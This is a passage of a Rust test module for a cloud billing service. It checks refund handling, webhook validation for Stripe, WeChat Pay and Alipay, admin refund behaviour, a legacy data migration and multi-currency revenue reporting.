                 CREATE TABLE relay_quotas (user_id TEXT PRIMARY KEY REFERENCES users(id), included_remaining_bytes INTEGER NOT NULL DEFAULT 0, topup_remaining_bytes INTEGER NOT NULL DEFAULT 0, total_used_bytes INTEGER NOT NULL DEFAULT 0, updated_at TEXT NOT NULL);
                 CREATE TABLE billing_orders (order_id TEXT PRIMARY KEY, user_id TEXT NOT NULL, sku TEXT NOT NULL, amount_cents INTEGER NOT NULL, status TEXT NOT NULL, created_at TEXT NOT NULL);
                 CREATE TABLE templates (id TEXT PRIMARY KEY, owner_user_id TEXT NOT NULL, slug TEXT NOT NULL, name TEXT NOT NULL, profile TEXT NOT NULL, visibility TEXT NOT NULL, latest_version TEXT NOT NULL, status TEXT NOT NULL, file_path TEXT NOT NULL, package_sha256 TEXT NOT NULL, description TEXT NOT NULL, created_at TEXT NOT NULL);",
            )
            .unwrap();
            conn.execute(
                "INSERT INTO users (id, email, password_hash, created_at) VALUES ('usr_leg1', 'leg1@test.dev', 'x', ?1)",
                params![now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO memberships (user_id, status, expires_at, updated_at) VALUES ('usr_leg1', 'active', ?1, ?2)",
                params![exp_730, now_str],
            )
            .unwrap();
            conn.execute(
                "INSERT INTO relay_quotas (user_id, included_remaining_bytes, topup_remaining_bytes, total_used_bytes, updated_at) VALUES ('usr_leg1', 777777, 222222, 0, ?1)",
                params![now_str],
            )
            .unwrap();
        }
        for _ in 0..2 {
            let db = CloudDb::open(&upg_path).unwrap();
            let conn = db.conn.lock().unwrap();
            let (gid, days, inc): (String, i64, i64) = conn
                .query_row(
                    "SELECT grant_id, days, included_remaining_bytes FROM membership_grants WHERE user_id = 'usr_leg1'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?, r.get(2)?)),
                )
                .unwrap();
            assert_eq!(gid, "mgr_legacy_usr_leg1");
            assert!((729..=731).contains(&days));
            assert_eq!(inc, 777_777);
            let (bid, rem): (String, i64) = conn
                .query_row(
                    "SELECT batch_id, remaining_bytes FROM quota_topup_batches WHERE user_id = 'usr_leg1'",
                    [],
                    |r| Ok((r.get(0)?, r.get(1)?)),
                )
                .unwrap();
            assert_eq!(bid, "bat_legacy_usr_leg1");
            assert_eq!(rem, 222_222);
        }

        handle.abort();
    }

    #[tokio::test]
    async fn r11_s04_partial_refunds_preserve_entitlements_until_cumulative_full_refund() {
        use crate::payment_providers::test_keys::{
            MERCHANT_PKCS8_PRIV, PLATFORM_SPKI_PUB,
        };

        let api_v3_key = "wpmmcc_wechat_v3_key_32bytes_ok!";
        let dir = TempDir::new("r11-partial-refunds");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true)
        .with_alipay_rsa2_config(
            None,
            Some("2026000199998888".into()),
            Some(MERCHANT_PKCS8_PRIV.into()),
            Some(PLATFORM_SPKI_PUB.into()),
            None,
        )
        .with_wechat_pay_v3_config(
            None,
            Some("1900009999".into()),
            Some("wx9999888877776666".into()),
            Some("SER_R11_01".into()),
            Some(api_v3_key.into()),
            Some(MERCHANT_PKCS8_PRIV.into()),
            Some(PLATFORM_SPKI_PUB.into()),
            None,
        );
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let now_ts = Utc::now().timestamp();

        // 1. Stripe refund.updated partial (1 of 1500) + duplicate replay + cumulative completion (1499)
        let (_u1, tok1) = register_and_pay(&client, &base, "p1@r11.test", false).await;
        let chk1: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok1)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord1 = chk1["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord1, Some("pi_r11_01")).await;

        let part1 = serde_json::to_vec(&serde_json::json!({
            "id": "evt_r11_ref1",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_r11_part1",
                    "status": "succeeded",
                    "amount": 1,
                    "payment_intent": "pi_r11_01"
                }
            }
        }))
        .unwrap();
        let r_part1: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &part1))
            .header("Content-Type", "application/json")
            .body(part1.clone())
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r_part1["action"], "partially_refunded");

        // Replaying the exact same partial refund MUST be deduplicated without double-counting!
        let r_part1_dup: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &part1))
            .header("Content-Type", "application/json")
            .body(part1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r_part1_dup["action"], "duplicate_partial_refund");

        let me1_part: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me1_part["is_paid_member"], true);

        let rcpt1_part: serde_json::Value = client
            .get(format!("{base}/v1/billing/orders/{ord1}/receipt"))
            .bearer_auth(&tok1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(rcpt1_part["status"], "paid");
        assert_eq!(rcpt1_part["refunded_amount_cents"], 1);
        assert_eq!(rcpt1_part["refund_channel_status"], "partially_refunded");

        // Second refund covering remaining 1499 cents completes full refund & revokes membership!
        let part2 = serde_json::to_vec(&serde_json::json!({
            "id": "evt_r11_ref2",
            "type": "refund.updated",
            "data": {
                "object": {
                    "id": "re_r11_part2",
                    "status": "succeeded",
                    "amount": 1499,
                    "payment_intent": "pi_r11_01"
                }
            }
        }))
        .unwrap();
        let r_part2: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &part2))
            .header("Content-Type", "application/json")
            .body(part2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(r_part2["action"], "refunded");

        let me1_done: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok1)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me1_done["is_paid_member"], false);

        // 2. Stripe charge.refunded cumulative amount_refunded = 1 -> stays paid; 1500 -> revokes!
        let (_u2, tok2) = register_and_pay(&client, &base, "p2@r11.test", false).await;
        let chk2: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok2)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord2 = chk2["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord2, Some("pi_r11_02")).await;

        let ch_part = serde_json::to_vec(&serde_json::json!({
            "id": "evt_ch_part_1",
            "type": "charge.refunded",
            "data": {
                "object": {
                    "id": "ch_r11_02",
                    "payment_intent": "pi_r11_02",
                    "amount": 1500,
                    "amount_refunded": 1,
                    "refunded": false,
                    "refunds": { "data": [{ "id": "re_ch_p1" }] }
                }
            }
        }))
        .unwrap();
        let ch_part_resp: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &ch_part))
            .header("Content-Type", "application/json")
            .body(ch_part)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ch_part_resp["action"], "partially_refunded");

        let me2_part: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me2_part["is_paid_member"], true);

        let ch_full = serde_json::to_vec(&serde_json::json!({
            "id": "evt_ch_full_2",
            "type": "charge.refunded",
            "data": {
                "object": {
                    "id": "ch_r11_02",
                    "payment_intent": "pi_r11_02",
                    "amount": 1500,
                    "amount_refunded": 1500,
                    "refunded": true,
                    "refunds": { "data": [{ "id": "re_ch_p2" }] }
                }
            }
        }))
        .unwrap();
        let ch_full_resp: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header("Stripe-Signature", stripe_sign_header("bill_sec", now_ts, &ch_full))
            .header("Content-Type", "application/json")
            .body(ch_full)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ch_full_resp["action"], "refunded");

        let me2_done: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok2)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me2_done["is_paid_member"], false);

        // 3. WeChat Pay v3 REFUND.SUCCESS partial (1 fen of 10800) -> stays paid; +10799 -> revokes!
        let (_u3, tok3) = register_and_pay(&client, &base, "p3@r11.test", false).await;
        let chk3: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok3)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "wechat_pay" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord3 = chk3["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord3, Some("wx_tx_r11_03")).await;

        let (wx_p1_env, wx_p1_sig) = build_wechat_v3_signed_envelope(
            api_v3_key,
            "REFUND.SUCCESS",
            "refund",
            "wxpartn12345",
            &serde_json::json!({
                "mchid": "1900009999",
                "out_trade_no": ord3,
                "out_refund_no": "ref_wx_p1",
                "refund_id": "503_r11_p1",
                "refund_status": "SUCCESS",
                "amount": { "total": 10800, "refund": 1 }
            }),
            now_ts,
            "wxpart1hdr",
        );
        let wx_p1_resp: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "wxpart1hdr")
            .header("Wechatpay-Signature", wx_p1_sig)
            .header("Wechatpay-Serial", "PLAT_SERIAL_01")
            .header("Content-Type", "application/json")
            .body(wx_p1_env)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(wx_p1_resp["action"], "partially_refunded");

        let me3_part: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok3)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me3_part["is_paid_member"], true);

        let (wx_p2_env, wx_p2_sig) = build_wechat_v3_signed_envelope(
            api_v3_key,
            "REFUND.SUCCESS",
            "refund",
            "wxpartn67890",
            &serde_json::json!({
                "mchid": "1900009999",
                "out_trade_no": ord3,
                "out_refund_no": "ref_wx_p2",
                "refund_id": "503_r11_p2",
                "refund_status": "SUCCESS",
                "amount": { "total": 10800, "refund": 10799 }
            }),
            now_ts,
            "wxpart2hdr",
        );
        let wx_p2_resp: serde_json::Value = client
            .post(format!("{base}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "wxpart2hdr")
            .header("Wechatpay-Signature", wx_p2_sig)
            .header("Wechatpay-Serial", "PLAT_SERIAL_01")
            .header("Content-Type", "application/json")
            .body(wx_p2_env)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(wx_p2_resp["action"], "refunded");

        let me3_done: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok3)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me3_done["is_paid_member"], false);

        // 4. Alipay TRADE_CLOSED partial refund_fee=0.01 (1 fen of 10800) -> stays paid; +107.99 -> revokes!
        let (_u4, tok4) = register_and_pay(&client, &base, "p4@r11.test", false).await;
        let chk4: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok4)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "alipay" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let ord4 = chk4["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &ord4, Some("ali_tx_r11_04")).await;

        let mut ali_p1 = std::collections::BTreeMap::new();
        ali_p1.insert("app_id".into(), "2026000199998888".into());
        ali_p1.insert("out_trade_no".into(), ord4.clone());
        ali_p1.insert("trade_no".into(), "ali_tx_r11_04".into());
        ali_p1.insert("trade_status".into(), "TRADE_CLOSED".into());
        ali_p1.insert("out_biz_no".into(), "ali_part_1".into());
        ali_p1.insert("refund_fee".into(), "0.01".into());
        let ali_p1_resp = client
            .post(format!("{base}/v1/billing/webhook/alipay"))
            .form(&build_alipay_signed_form(ali_p1))
            .send()
            .await
            .unwrap();
        assert_eq!(ali_p1_resp.status(), StatusCode::OK);
        assert_eq!(ali_p1_resp.text().await.unwrap(), "success");

        let me4_part: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok4)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me4_part["is_paid_member"], true);

        let mut ali_p2 = std::collections::BTreeMap::new();
        ali_p2.insert("app_id".into(), "2026000199998888".into());
        ali_p2.insert("out_trade_no".into(), ord4.clone());
        ali_p2.insert("trade_no".into(), "ali_tx_r11_04".into());
        ali_p2.insert("trade_status".into(), "TRADE_CLOSED".into());
        ali_p2.insert("out_biz_no".into(), "ali_part_2".into());
        ali_p2.insert("refund_fee".into(), "107.99".into());
        let ali_p2_resp = client
            .post(format!("{base}/v1/billing/webhook/alipay"))
            .form(&build_alipay_signed_form(ali_p2))
            .send()
            .await
            .unwrap();
        assert_eq!(ali_p2_resp.status(), StatusCode::OK);
        assert_eq!(ali_p2_resp.text().await.unwrap(), "success");

        let me4_done: serde_json::Value = client
            .get(format!("{base}/v1/me"))
            .bearer_auth(&tok4)
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(me4_done["is_paid_member"], false);

        handle.abort();
    }

    #[tokio::test]
    async fn r12_non_sandbox_orders_reject_refund_without_live_gateway_502() {
        let (_dir, _state, base, handle) = spawn_cloud("r12-strict-channel").await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();

        for provider in ["stripe", "alipay", "wechat_pay"] {
            let (_uid, tok) =
                register_and_pay(&client, &base, &format!("{provider}@r12.test"), false).await;
            let chk: serde_json::Value = client
                .post(format!("{base}/v1/billing/checkout"))
                .bearer_auth(&tok)
                .json(&serde_json::json!({
                    "sku": "membership_annual_15usd",
                    "provider": provider
                }))
                .send()
                .await
                .unwrap()
                .json()
                .await
                .unwrap();
            let ord = chk["order_id"].as_str().unwrap().to_string();
            settle_order_internal(&client, &base, &ord, Some("trade_r12")).await;

            // Admin refund without live gateway MUST return 502 and keep order paid + membership active!
            let ref_resp = client
                .post(format!("{base}/v1/admin/orders/{ord}/refund"))
                .header("X-Admin-Secret", "admin_sec")
                .json(&serde_json::json!({ "reason": "no gateway configured" }))
                .send()
                .await
                .unwrap();
            assert_eq!(
                ref_resp.status(),
                StatusCode::BAD_GATEWAY,
                "provider {provider} without live gateway must return 502"
            );
            let ref_json: serde_json::Value = ref_resp.json().await.unwrap();
            assert_eq!(ref_json["ok"], false);
            assert_eq!(ref_json["order_status"], "paid");
            assert_eq!(ref_json["refund_channel_status"], "failed");
            assert!(
                ref_json["error"]
                    .as_str()
                    .unwrap()
                    .contains("缺少上游退款配置")
            );

            let me: serde_json::Value = client
                .get(format!("{base}/v1/me"))
                .bearer_auth(&tok)
                .send()
                .await
                .unwrap()
                .json()
                .await
                .unwrap();
            assert_eq!(me["is_paid_member"], true);
        }

        // Sandbox order STILL works with `sandbox_ledger_only`!
        let (_sb_uid, sb_tok) = register_and_pay(&client, &base, "sb@r12.test", false).await;
        let sb_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&sb_tok)
            .json(&serde_json::json!({
                "sku": "membership_annual_15usd",
                "provider": "sandbox"
            }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        let sb_ord = sb_chk["order_id"].as_str().unwrap().to_string();
        settle_order_internal(&client, &base, &sb_ord, None).await;
        let sb_ref: serde_json::Value = client
            .post(format!("{base}/v1/admin/orders/{sb_ord}/refund"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(sb_ref["status"], "refunded");
        assert_eq!(sb_ref["refund_channel_status"], "sandbox_ledger_only");

        handle.abort();
    }

    #[tokio::test]
    async fn r13_s01_s02_multicurrency_pricing_inbound_webhook_checks_and_split_overview() {
        use crate::payment_providers::test_keys::{MERCHANT_PKCS8_PRIV, PLATFORM_SPKI_PUB};

        let api_v3_key = "wpmmcc_wechat_v3_key_32bytes_ok!";
        let dir = TempDir::new("r13-s01-s02");
        let db = CloudDb::open(&dir.0.join("cloud.sqlite")).unwrap();
        let state = CloudState::new(
            db,
            dir.0.join("storage"),
            "bill_sec".into(),
            "internal_sec".into(),
            "cdn_sec".into(),
            "admin_sec".into(),
        )
        .unwrap()
        .with_allow_mock_checkout_fallback(true)
        .with_alipay_rsa2_config(
            None,
            Some("2026000199998888".into()),
            Some(MERCHANT_PKCS8_PRIV.into()),
            Some(PLATFORM_SPKI_PUB.into()),
            None,
        )
        .with_wechat_pay_v3_config(
            None,
            Some("1900009999".into()),
            Some("wx9999888877776666".into()),
            Some("SER_R13_01".into()),
            Some(api_v3_key.into()),
            Some(MERCHANT_PKCS8_PRIV.into()),
            Some(PLATFORM_SPKI_PUB.into()),
            None,
        );
        let (base, handle) = spawn_cloud_with_state(state).await;
        let client = reqwest::Client::builder().no_proxy().build().unwrap();
        let now_ts = Utc::now().timestamp();

        let (_uid, tok) = register_and_pay(&client, &base, "multi@r13.test", false).await;

        // 1. Stripe USD order ($15.00 = 1500)
        let stripe_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "stripe" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(stripe_chk["currency"], "USD");
        assert_eq!(stripe_chk["amount_cents"], 1500);
        let stripe_ord = stripe_chk["order_id"].as_str().unwrap().to_string();

        // S-01: Stripe mismatched amount_total -> 400; mismatched currency -> 400
        let bad_stripe_amt = serde_json::to_vec(&serde_json::json!({
            "id": "evt_s01_bad_amt",
            "type": "checkout.session.completed",
            "data": {
                "object": {
                    "id": "cs_bad_amt",
                    "payment_status": "paid",
                    "amount_total": 1,
                    "currency": "usd",
                    "metadata": { "order_id": stripe_ord }
                }
            }
        }))
        .unwrap();
        let resp_bad_amt = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header(
                "Stripe-Signature",
                stripe_sign_header("bill_sec", now_ts, &bad_stripe_amt),
            )
            .header("Content-Type", "application/json")
            .body(bad_stripe_amt)
            .send()
            .await
            .unwrap();
        assert_eq!(resp_bad_amt.status(), StatusCode::BAD_REQUEST);

        let bad_stripe_cur = serde_json::to_vec(&serde_json::json!({
            "id": "evt_s01_bad_cur",
            "type": "checkout.session.completed",
            "data": {
                "object": {
                    "id": "cs_bad_cur",
                    "payment_status": "paid",
                    "amount_total": 1500,
                    "currency": "cny",
                    "metadata": { "order_id": stripe_ord }
                }
            }
        }))
        .unwrap();
        let resp_bad_cur = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header(
                "Stripe-Signature",
                stripe_sign_header("bill_sec", now_ts, &bad_stripe_cur),
            )
            .header("Content-Type", "application/json")
            .body(bad_stripe_cur)
            .send()
            .await
            .unwrap();
        assert_eq!(resp_bad_cur.status(), StatusCode::BAD_REQUEST);

        // Matching Stripe amount_total=1500 & currency=usd succeeds!
        let ok_stripe = serde_json::to_vec(&serde_json::json!({
            "id": "evt_s01_ok",
            "type": "checkout.session.completed",
            "data": {
                "object": {
                    "id": "cs_ok",
                    "payment_status": "paid",
                    "payment_intent": "pi_s01_ok",
                    "amount_total": 1500,
                    "currency": "usd",
                    "metadata": { "order_id": stripe_ord }
                }
            }
        }))
        .unwrap();
        let resp_ok_stripe = client
            .post(format!("{base}/v1/billing/webhook/stripe"))
            .header(
                "Stripe-Signature",
                stripe_sign_header("bill_sec", now_ts, &ok_stripe),
            )
            .header("Content-Type", "application/json")
            .body(ok_stripe)
            .send()
            .await
            .unwrap();
        assert_eq!(resp_ok_stripe.status(), StatusCode::OK);

        // 2. Alipay CNY order (¥108.00 = 10800)
        let ali_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "membership_annual_15usd", "provider": "alipay" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ali_chk["currency"], "CNY");
        assert_eq!(ali_chk["amount_cents"], 10800);
        let ali_ord = ali_chk["order_id"].as_str().unwrap().to_string();

        // S-01: Alipay wrong app_id -> 400; wrong total_amount -> 400
        let mut ali_bad_app = std::collections::BTreeMap::new();
        ali_bad_app.insert("app_id".into(), "2099999999999999".into());
        ali_bad_app.insert("out_trade_no".into(), ali_ord.clone());
        ali_bad_app.insert("trade_status".into(), "TRADE_SUCCESS".into());
        ali_bad_app.insert("total_amount".into(), "108.00".into());
        let resp_ali_app = client
            .post(format!("{base}/v1/billing/webhook/alipay"))
            .form(&build_alipay_signed_form(ali_bad_app))
            .send()
            .await
            .unwrap();
        assert_eq!(resp_ali_app.status(), StatusCode::BAD_REQUEST);

        let mut ali_bad_amt = std::collections::BTreeMap::new();
        ali_bad_amt.insert("app_id".into(), "2026000199998888".into());
        ali_bad_amt.insert("out_trade_no".into(), ali_ord.clone());
        ali_bad_amt.insert("trade_status".into(), "TRADE_SUCCESS".into());
        ali_bad_amt.insert("total_amount".into(), "15.00".into());
        let resp_ali_amt = client
            .post(format!("{base}/v1/billing/webhook/alipay"))
            .form(&build_alipay_signed_form(ali_bad_amt))
            .send()
            .await
            .unwrap();
        assert_eq!(resp_ali_amt.status(), StatusCode::BAD_REQUEST);

        // Matching Alipay notify succeeds with exact plaintext "success" (R-14)!
        let mut ali_ok = std::collections::BTreeMap::new();
        ali_ok.insert("app_id".into(), "2026000199998888".into());
        ali_ok.insert("out_trade_no".into(), ali_ord.clone());
        ali_ok.insert("trade_no".into(), "ali_s01_001".into());
        ali_ok.insert("trade_status".into(), "TRADE_SUCCESS".into());
        ali_ok.insert("total_amount".into(), "108.00".into());
        let resp_ali_ok = client
            .post(format!("{base}/v1/billing/webhook/alipay"))
            .form(&build_alipay_signed_form(ali_ok))
            .send()
            .await
            .unwrap();
        assert_eq!(resp_ali_ok.status(), StatusCode::OK);
        assert_eq!(resp_ali_ok.text().await.unwrap(), "success");

        // 3. WeChat CNY top-up order (¥22.00 = 2200)
        let wx_chk: serde_json::Value = client
            .post(format!("{base}/v1/billing/checkout"))
            .bearer_auth(&tok)
            .json(&serde_json::json!({ "sku": "relay_topup_1tb_3usd", "provider": "wechat_pay" }))
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(wx_chk["currency"], "CNY");
        assert_eq!(wx_chk["amount_cents"], 2200);
        let wx_ord = wx_chk["order_id"].as_str().unwrap().to_string();

        // S-01: WeChat wrong mchid, wrong appid, wrong total, wrong currency -> ALL 400!
        for (idx, bad_payload) in [
            serde_json::json!({
                "mchid": "9999999999",
                "appid": "wx9999888877776666",
                "out_trade_no": wx_ord,
                "trade_state": "SUCCESS",
                "amount": { "total": 2200, "currency": "CNY" }
            }),
            serde_json::json!({
                "mchid": "1900009999",
                "appid": "wx0000000000000000",
                "out_trade_no": wx_ord,
                "trade_state": "SUCCESS",
                "amount": { "total": 2200, "currency": "CNY" }
            }),
            serde_json::json!({
                "mchid": "1900009999",
                "appid": "wx9999888877776666",
                "out_trade_no": wx_ord,
                "trade_state": "SUCCESS",
                "amount": { "total": 300, "currency": "CNY" }
            }),
            serde_json::json!({
                "mchid": "1900009999",
                "appid": "wx9999888877776666",
                "out_trade_no": wx_ord,
                "trade_state": "SUCCESS",
                "amount": { "total": 2200, "currency": "USD" }
            }),
        ]
        .into_iter()
        .enumerate()
        {
            let (env, sig) = build_wechat_v3_signed_envelope(
                api_v3_key,
                "TRANSACTION.SUCCESS",
                "transaction",
                &format!("badwxnc0000{idx}"),
                &bad_payload,
                now_ts,
                &format!("badwxhdr{idx}"),
            );
            let r = client
                .post(format!("{base}/v1/billing/webhook/wechat"))
                .header("Wechatpay-Timestamp", now_ts.to_string())
                .header("Wechatpay-Nonce", format!("badwxhdr{idx}"))
                .header("Wechatpay-Signature", sig)
                .header("Wechatpay-Serial", "PLAT_SERIAL_01")
                .header("Content-Type", "application/json")
                .body(env)
                .send()
                .await
                .unwrap();
            assert_eq!(
                r.status(),
                StatusCode::BAD_REQUEST,
                "WeChat mismatch case #{idx} must return 400"
            );
        }

        // Valid WeChat notify succeeds!
        let (wx_ok_env, wx_ok_sig) = build_wechat_v3_signed_envelope(
            api_v3_key,
            "TRANSACTION.SUCCESS",
            "transaction",
            "okwxnc000001",
            &serde_json::json!({
                "mchid": "1900009999",
                "appid": "wx9999888877776666",
                "out_trade_no": wx_ord,
                "transaction_id": "wx_s01_ok_01",
                "trade_state": "SUCCESS",
                "amount": { "total": 2200, "currency": "CNY" }
            }),
            now_ts,
            "okwxhdr01",
        );
        let resp_wx_ok = client
            .post(format!("{base}/v1/billing/webhook/wechat"))
            .header("Wechatpay-Timestamp", now_ts.to_string())
            .header("Wechatpay-Nonce", "okwxhdr01")
            .header("Wechatpay-Signature", wx_ok_sig)
            .header("Wechatpay-Serial", "PLAT_SERIAL_01")
            .header("Content-Type", "application/json")
            .body(wx_ok_env)
            .send()
            .await
            .unwrap();
        assert_eq!(resp_wx_ok.status(), StatusCode::OK);

        // S-02: /v1/admin/overview reports USD cents and CNY fen separately (NEVER naively summed!)
        let ov: serde_json::Value = client
            .get(format!("{base}/v1/admin/overview"))
            .header("X-Admin-Secret", "admin_sec")
            .send()
            .await
            .unwrap()
            .json()
            .await
            .unwrap();
        assert_eq!(ov["orders_paid"], 3);
        assert_eq!(ov["total_revenue_usd_cents"], 1500);
        assert_eq!(ov["total_revenue_cny_fen"], 13000);
        assert_eq!(ov["total_revenue_cents"], 1500);
        assert_eq!(ov["revenue_by_currency"]["USD"], 1500);
        assert_eq!(ov["revenue_by_currency"]["CNY"], 13000);

        handle.abort();
    }

    #[tokio::test]
    async fn r15_legacy_stripe_refund_resolves_payment_intent_or_fails_safely() {
        use axum::extract::{Path as AxumPath, Query};
        use axum::routing::{get as axum_get, post as axum_post};
        use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
        use std::sync::Mutex;

        let refund_hits = Arc::new(AtomicUsize::new(0));
        let refund_hits_ref = refund_hits.clone();
        let saw_invalid_client_ref_param = Arc::new(AtomicBool::new(false));
        let saw_invalid_ref = saw_invalid_client_ref_param.clone();
        let captured_refund_bodies: Arc<Mutex<Vec<String>>> = Arc::new(Mutex::new(Vec::new()));
        let cap_ref = captured_refund_bodies.clone();
        let recoverable_session_order_id: Arc<Mutex<String>> = Arc::new(Mutex::new(String::new()));
        let rec_sess_ref = recoverable_session_order_id.clone();
        let recoverable_search_order_id: Arc<Mutex<String>> = Arc::new(Mutex::new(String::new()));
        let rec_search_ref = recoverable_search_order_id.clone();

        let mock_stripe = Router::new()
            .route(
                "/v1/payment_intents/search",
                axum_get(move |Query(q): Query<std::collections::BTreeMap<String, String>>| {
                    let rec_search = rec_search_ref.clone();
                    async move {
                        let query_str = q.get("query").cloned().unwrap_or_default();
                        let expected = rec_search.lock().unwrap().clone();
                        let mut data = vec![serde_json::json!({
                            "id": "pi_other_customer_search_do_not_refund",
                            "metadata": { "order_id": "ord_other_customer_999" }
                        })];
                        if !expected.is_empty() && query_str.contains(&expected) {
                            data.push(serde_json::json!({
                                "id": "pi_from_pi_search_77",
                                "metadata": { "order_id": expected }
                            }));
                        }
                        Json(serde_json::json!({ "data": data }))
                    }
                }),
            )
            .route(
                "/v1/checkout/sessions",
                axum_get(move |Query(q): Query<std::collections::BTreeMap<String, String>>| {
                    let rec = rec_sess_ref.clone();
                    let bad_param = saw_invalid_ref.clone();
                    async move {
                        // Real Stripe API rejects `client_reference_id` as an unknown query parameter with 400!
                        if q.contains_key("client_reference_id") {
                            bad_param.store(true, Ordering::SeqCst);
                            return (
                                StatusCode::BAD_REQUEST,
                                Json(serde_json::json!({
                                    "error": { "message": "Received unknown parameter: client_reference_id" }
                                })),
                            );
                        }
                        let expected = rec.lock().unwrap().clone();
                        let cursor = q.get("starting_after").map(String::as_str);
                        if cursor.is_none() {
                            // Page 1 ALWAYS returns another customer's session first (proving we NEVER fall back to `.first()`!)
                            (
                                StatusCode::OK,
                                Json(serde_json::json!({
                                    "has_more": true,
                                    "data": [{
                                        "id": "cs_other_customer_first",
                                        "client_reference_id": "ord_unrelated_customer_001",
                                        "payment_intent": "pi_WRONG_CUSTOMER_DO_NOT_REFUND"
                                    }]
                                })),
                            )
                        } else if cursor == Some("cs_other_customer_first") {
                            let mut page2 = vec![serde_json::json!({
                                "id": "cs_other_customer_page2",
                                "client_reference_id": "ord_unrelated_customer_002",
                                "payment_intent": "pi_WRONG_CUSTOMER_2"
                            })];
                            if !expected.is_empty() {
                                page2.push(serde_json::json!({
                                    "id": "cs_legacy_found_page2",
                                    "client_reference_id": expected,
